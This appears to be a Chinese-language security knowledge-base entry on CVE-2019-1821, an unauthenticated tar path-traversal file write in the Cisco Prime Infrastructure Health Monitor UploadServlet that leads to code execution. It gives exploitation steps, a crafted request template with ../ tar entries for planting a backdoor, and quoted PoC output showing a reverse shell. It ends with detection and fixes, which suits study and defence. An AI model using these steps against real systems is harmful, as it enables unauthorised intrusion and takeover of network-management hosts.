---
id: web-generic-file-upload-cisco-prime-healthmonitor-uploadservlet-tarslip
title: Cisco Prime Infrastructure Health Monitor UploadServlet 未授权 tar 路径穿越写文件：头部 Destination-Dir/Primary-IP 驱动 TarArchive 解压，prime 权限落任意文件 RCE
type: scenario
domain: web
path: web/generic/file-upload
technique: cisco-prime-healthmonitor-uploadservlet-tar-slip
tags:
- web
- file-upload
- path-traversal
- tar-slip
- zip-slip
- java
- servlet
- cisco
- prime-infrastructure
- cve-2019-1821
- rce
cve:
- CVE-2019-1821
severity: critical
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-16'
verification:
  verified_by: V1316
  verified_at: '2026-12-16T00:38:16+08:00'
  notes: 已对照原文核对：web.xml 中 UploadServlet(/servlet/UploadServlet) 入口与 com.cisco.common.ha.fileutil.UploadServlet 类名、请求头 Destination-Dir/Primary-IP/Filecount/Filename/Filesize/Compressed-Archive、PropertyManager.getInstance、tftpRoot token、FileExtractor/FileArchiver/ICE TarArchive(inStream,10240) 解压链及 extractEntry 无路径校验直接 FileOutputStream 写出，均与原文一致；CVE-2019-1821 与原文一致；PI 3.4.0(3.4.0.0.348) 为测试环境，原文未给明确受影响区间，未 set-versions 正确。
url: /docs/web/generic/file-upload/web-generic-file-upload-cisco-prime-healthmonitor-uploadservlet-tarslip/
draft: false
kb_aliases:
- CVE-2019-1821
- Cisco Prime UploadServlet
- Prime Infrastructure 未授权 RCE
- Health Monitor UploadServlet
- tftpRoot tar 穿越
- TarArchive 路径穿越
---

## 一句话结论

Cisco Prime Infrastructure 的 Health Monitor 组件（`/opt/CSCOlumos/healthmonitor/webapps/ROOT`）暴露未授权 Servlet `/servlet/UploadServlet`（`com.cisco.common.ha.fileutil.UploadServlet`）：它从请求头读取 `Destination-Dir`（目录 token，如 `tftpRoot`）、`Primary-IP`（`PropertyManager` 实例标识）、`Compressed-Archive` 等，调用 `FileExtractor`/`FileArchiver`/ICE tar 库的 `TarArchive` 把上传的 tar 逐条 `new FileOutputStream(destFile)` 落盘且不校验条目的 `../` 路径，构成未授权任意文件写（tar-slip），攻击者以 `prime` 用户身份写入任意文件（如后门/脚本）进而远程代码执行（CVE-2019-1821）。

## 原理

- **入口**：`WEB-INF/web.xml` 把 `UploadServlet` 映射到 `/servlet/UploadServlet`，属于 Health Monitor（架构图中的 Primary/Secondary HM，端口 8082）管理面；在配置了 High Availability 的环境下可访问，且该 Servlet 无鉴权。
- **参数全部来自 HTTP 头**：`Destination-Dir`（赋给 `destDir` token）、`Primary-IP`（`archiveOrigin`，用于 `PropertyManager.getInstance(archiveOrigin)`，必须是配置中的 HA 实例 IP；`pmanager.getOutputDirectory()` 得 `outDir`）、`Filecount`、`Filename`、`Filesize`（`Long.parseLong`）、`Compressed-Archive`（`"true"` 走 GZIPInputStream）。
- **目录 token 解析**：`FileExtractor.extractArchive` → `getDestinationDirectory(sourceIPAddr, destDirToken)`；token 必须是有效目录名，原文用 `tftpRoot`（`HighAvailabilityServerInstanceConfig` 中 `name.equalsIgnoreCase("tftpRoot")` → `getTftpRoot()`）。
- **解压链**：`FileArchiver.extractArchive(compressed, null, ifstream, destDir)` → 目录不存在则 `mkdirs()` → `setupReadArchive`（`compressed=true` 时包一层 `GZIPInputStream`）→ `new TarArchive(inStream, 10240)`（ICE Engineering Timothy Gerard Endres 的 Java tar 库）→ `TarArchive.extractContents(destDir)` → `extractEntry(destDir, entry)`。
- **漏洞根因**：`extractEntry` 对 tar 条目名不做路径校验，直接 `FileOutputStream out = new FileOutputStream(destFile); ... out.write(rdbuf, 0, numRead)`，条目名中的 `../` 可逃出 `destDir` 写任意路径文件（zip-slip/tar-slip），以 Java 容器用户 `prime` 权限落盘。
- **从任意文件写到 RCE**：可写 Web 目录/启动脚本/计划任务等（原文 PoC `poc.py` 直接“planted backdoor”，随后收到反弹 shell，说明以 prime 权限执行了代码）；后续再用同产品的 `runrshell` 参数注入提到 root。
- **影响环境**：原文在 `PI-APL-3.4.0.0.348-1-K9.iso`（3.4.0 build 3.4.0.0.348）复现；其测试的补丁为 `PI_3_4_1-1.0.27.ubf`（作者无认证未能验证补丁效果）。注意该 ICE tar 解压代码被多个项目（如 radare2 的 `TarArchive.java`）引用，同类路径穿越可能存在于其他使用方。

## 触发条件

- 目标部署 Cisco Prime Infrastructure（原文版本 3.4.0，Health Monitor 组件存在），并已配置 High Availability（HM 管理面启用、可访问 `/servlet/UploadServlet`）。
- 攻击者无需认证即可访问该 Servlet；请求头 `Primary-IP` 指向配置中的 HA 实例 IP（可通过信息泄漏/默认值推断），`Destination-Dir` 使用有效目录 token（如 `tftpRoot`）。
- 能构造含 `../` 路径的 tar（或 gzip 压缩 tar）条目上传。
- 目标目录可写（`prime` 用户权限下的目录，如 Web 应用可写目录或可执行路径）。

## 利用步骤

1. 确认目标 Prime Infrastructure 版本与 Health Monitor 可达（如 8082 端口页面）。
2. 构造 tar 包：条目名用 `../../...` 指到目标路径（相对 `destDir`，例如从 tftpRoot 目录逃逸到可写/可执行目录），内容为后门脚本/WebShell/可被加载的文件。
3. 向 `/servlet/UploadServlet` 发送 multipart POST（单个 file 类型条目，不能是 form field），请求头：`Destination-Dir: tftpRoot`、`Primary-IP: <HA 实例 IP>`、`Compressed-Archive: false`（或 true 且上传 gzip tar）、`Filename`、`Filesize`、`Filecount`。
4. 服务端 `TarArchive.extractContents` 将条目写到逃逸路径（`prime` 权限），触发后门（如原文 PoC 打印 `planted backdoor!` 并收到目标回连 shell）。
5. 拿到 `prime` shell 后可用 `runrshell` 参数注入提权到 root（见关联卡）。

## PoC

```text
# PoC 运行（原文）
$ ./poc.py <target> <connectback:port>
(+) planted backdoor!
(+) starting handler on port 4444
(+) connection from 192.168.100.123
(+) pop thy shell!
python -c 'import pty; pty.spawn("/bin/bash")'
[prime@piconsole CSCOlumos]$ id    # prime 用户 shell
```

```text
# 触发请求头（示意）
POST /servlet/UploadServlet HTTP/1.1
Host: target:8082
Destination-Dir: tftpRoot
Primary-IP: 192.168.100.125
Filecount: 1
Filename: payload.tar
Filesize: <len>
Compressed-Archive: false
Content-Type: multipart/form-data; boundary=...

<multipart file content = tar，条目名含 ../../../../opt/... 或 webapps 可写目录>
```

```java
// 漏洞点（TarArchive.extractEntry 摘要）：无路径校验直接写出
FileOutputStream out = new FileOutputStream(destFile); // destFile 由 entry name 拼 destDir
...
out.write(rdbuf, 0, numRead);
```

## 变体与关联

- 同类 tar/zip 路径穿越（zip-slip）机制：[[web-generic-file-upload-ant-zipslip-leading-dotdot-prefix-bypass]]、[[web-generic-file-upload-archive-symlink-extract-read-write]]、[[web-generic-file-upload-go-tar-utils-slip-config-jwt-forgery]]、[[web-java-component-vcenter-cve-2021-21972-evilarc-windows-jsp-linux-ssh]]（vCenter uploadova 解压 TAR 条目 ../ 穿越）。
- 后续本地提权：[[pentest-privilege-escalation-cisco-prime-runrshell-argument-injection-root]]（同产品 `runrshell` 参数注入 prime→root，CVE-2018-15379 未修好）。
- 关联思路：ICE `TarArchive` 被 radare2 等大量项目引用（原文提示 `radare2-installer/src/com/ice/tar/TarArchive.java` 存在类似问题），审计其他 Java tar 解压实现时同模式可查。
- 边界：未配置 HA / Health Monitor 不可达时入口不存在；目录 token 不在白名单或 `Primary-IP` 与配置不匹配会抛异常；高版本仍可能受同样 tar-slip 影响（原文朋友在 3.5 复现了同组件相关漏洞，但补丁效果未验证）。

## 检测与防御

- 检测：对 `/servlet/UploadServlet` 的未授权访问与异常请求头（`Destination-Dir`、`Primary-IP`、`Compressed-Archive`）；上传 tar/gzip 中出现 `../` 或绝对路径条目；`tftpRoot` 等目录出现异常新文件；Java 进程创建可执行文件或后门。
- 修复：为 Health Monitor Servlet 增加鉴权/限制来源；解压时校验 tar entry 规范化路径（拒绝 `../`、绝对路径、符号链接）；解压目录写入白名单并禁止执行；限制 `Destination-Dir` token 与 `Primary-IP` 校验；升级到含修复的版本。
- 加固：将 HM 管理面移出不可信网络；最小化 `prime` 用户权限；监控异常文件写入与反向连接。
